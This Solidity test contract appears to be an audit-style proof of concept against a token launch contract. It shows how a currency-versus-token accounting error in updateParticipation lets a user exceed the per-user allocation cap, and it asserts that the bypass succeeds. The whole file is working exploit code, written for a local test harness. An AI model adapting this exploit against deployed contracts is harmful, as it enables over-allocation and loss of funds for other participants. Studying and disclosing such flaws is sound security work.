// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L02_r4 is ExhibitHarness {
    bytes32 groupId = "grpPriceHalf";
    bytes32 userId = "userA";
    uint256 constant MAX_PER_USER = 3000 ether;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _measureToken(address(currency));

        _setupGroupHalfPrice();

        // user1 participates with 1000 tokens (costs 500 currency at 0.5 price)
        _participate("P1", 1000 ether);

        // update to 3000 tokens: additionalCurrency = 1000, but userTokens map
        // is updated by the CURRENCY delta instead of the token delta (1000 -> 2000, should be 3000)
        _update("P1", "P2", 3000 ether);

        // Now the map says 2000 while the user really holds 3000 tokens.
        // Second increase to 4000 tokens: additionalCurrency = 500, check uses
        // 2000 + 500 = 2500 <= max 3000, so it passes even though the user's
        // real total (4000) exceeds maxTokenAmountPerUser. On correct accounting
        // (3000 + 1000 tokens) this must revert.
        UpdateParticipationRequest memory req = _mkUpdate("P2", "P3", 4000 ether);
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, req, _signRequest(abi.encode(req)));
        vm.startPrank(user1);
        bool ok = _bypass("updateParticipation exceeding maxTokenAmountPerUser", address(launch), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        // Confirm the accounting corruption: map under-reports the user's tokens
        uint256 mapped = launch.getUserTokensByLaunchGroup(groupId, userId);
        ParticipationInfo memory info = launch.getParticipationInfo("P3");
        assertEq(info.tokenAmount, 4000 ether, "P3 tokens");
        assertLt(mapped, info.tokenAmount, "user token accounting corrupted");
        assertGt(info.tokenAmount, MAX_PER_USER, "user exceeded max allocation");
    }

    function _setupGroupHalfPrice() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 0.5 ether, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 ether,
            minTokenAmountPerUser: 500 ether,
            maxTokenAmountPerUser: MAX_PER_USER,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate(bytes32 pid, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: pid,
            userId: userId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(bytes32 prevId, bytes32 newId, uint256 tokenAmount) private {
        UpdateParticipationRequest memory req = _mkUpdate(prevId, newId, tokenAmount);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }

    function _mkUpdate(bytes32 prevId, bytes32 newId, uint256 tokenAmount)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
